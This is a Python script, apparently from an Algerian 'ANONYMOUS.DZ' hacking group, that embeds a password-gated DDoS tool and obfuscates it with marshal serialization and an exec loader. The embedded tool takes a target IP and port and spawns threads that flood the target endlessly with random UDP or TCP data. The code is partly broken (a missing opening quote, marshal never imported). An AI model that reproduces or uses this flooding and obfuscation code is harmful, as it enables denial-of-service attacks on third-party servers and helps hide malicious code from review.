
# Define the code you want to obfuscate
code = import random
import socket
import threading
import platform

# ============ كلمة المرور ============
pass_input = input("كلمة المرور UgS.DZ : ")
if pass_input not in ["user", "User", "USER", "ugc", "Ugc", "UgC", "UGC"]:
    print("PASSWORD NOT FUND")
    exit()
# ======================================

RED = '\033[91m'    
RESET = '\033[0m'   

if platform.system() == 'Googel cloud':
    print(f"""{RED}
 TEAM UgS.DZ is Presenting to you :
                                                                                        
╭━━━┳━╮╱╭┳━━━┳━╮╱╭┳╮╱╱╭┳━╮╭━┳━━━┳╮╱╭┳━━━╮
┃╭━╮┃┃╰╮┃┃╭━╮┃┃╰╮┃┃╰╮╭╯┃┃╰╯┃┃╭━╮┃┃╱┃┃╭━╮┃
┃┃╱┃┃╭╮╰╯┃┃╱┃┃╭╮╰╯┣╮╰╯╭┫╭╮╭╮┃┃╱┃┃┃╱┃┃╰━━╮
┃╰━╯┃┃╰╮┃┃┃╱┃┃┃╰╮┃┃╰╮╭╯┃┃┃┃┃┃┃╱┃┃┃╱┃┣━━╮┃
┃╭━╮┃┃╱┃┃┃╰━╯┃┃╱┃┃┃╱┃┃╱┃┃┃┃┃┃╰━╯┃╰━╯┃╰━╯┃
╰╯╱╰┻╯╱╰━┻━━━┻╯╱╰━╯╱╰╯╱╰╯╰╯╰┻━━━┻━━━┻━━━╯                                    {RESET}
    """)
else:
    print(f"""{RED}
 TEAM ANONYMOUS is Presenting to you :
                                                                                        
╭━━━┳━╮╱╭┳━━━┳━╮╱╭┳╮╱╱╭┳━╮╭━┳━━━┳╮╱╭┳━━━╮
┃╭━╮┃┃╰╮┃┃╭━╮┃┃╰╮┃┃╰╮╭╯┃┃╰╯┃┃╭━╮┃┃╱┃┃╭━╮┃
┃┃╱┃┃╭╮╰╯┃┃╱┃┃╭╮╰╯┣╮╰╯╭┫╭╮╭╮┃┃╱┃┃┃╱┃┃╰━━╮
┃╰━╯┃┃╰╮┃┃┃╱┃┃┃╰╮┃┃╰╮╭╯┃┃┃┃┃┃┃╱┃┃┃╱┃┣━━╮┃
┃╭━╮┃┃╱┃┃┃╰━╯┃┃╱┃┃┃╱┃┃╱┃┃┃┃┃┃╰━╯┃╰━╯┃╰━╯┃
╰╯╱╰┻╯╱╰━┻━━━┻╯╱╰━╯╱╰╯╱╰╯╰╯╰┻━━━┻━━━┻━━━╯                                   {RESET}
    """)

print("DDos")

ip = str(input("                    Server ip ANONYMOUS.DZ :"))
port = int(input("                   port ANONYMOUS.DZ :"))
choice = str(input("                    DDoS Attack?? (y/n) X :"))
times = int(input("                    Paket ANONYMOUS.DZ  :"))
threads = int(input("                    threads ANONYMOUS.DZ :"))

def run():
    data = random._urandom(20000)
    i = random.choice(("[-]","[•]","[×]"))
    while True:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            addr = (str(ip), int(port))
            for x in range(times):
                s.sendto(data, addr)
            s.close()
            print(i + " TEAM ANONYMOUS.DZ $$$$")
        except:
            print("[!]server is dawn by ANONYMOUS.DZ!!!")
            s.close()

def run2():
    data = random._urandom(5000)
    i = random.choice(("[-]","[+]","[x]"))
    while True:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.connect((ip, port))
            s.send(data)
            for x in range(times):
                s.send(data)
            print(i + " TEAM ANONYMOUS.DZ TA9TA7EM!")
            s.close()
        except:
            s.close()
            print("[*] SERVER ANONYMOUS.DZ DOWN")

for y in range(threads):
    if choice == 'y':
        th = threading.Thread(target=run)
        th.start()
    else:
        th = threading.Thread(target=run2)
        th.start()  
import os
import random
print("zaid")
"""
# Compile the code into bytecode
compiled_code = compile(code, "", "exec")
# Serialize the compiled code using marshal
serialized_code = marshal.dumps(compiled_code)
# Create a new Python script that will deserialize and execute the code
obfuscated_script = f"""
import marshal
exec(marshal.loads({repr(serialized_code)}))
"""
# Print the obfuscated script
print(obfuscated_script)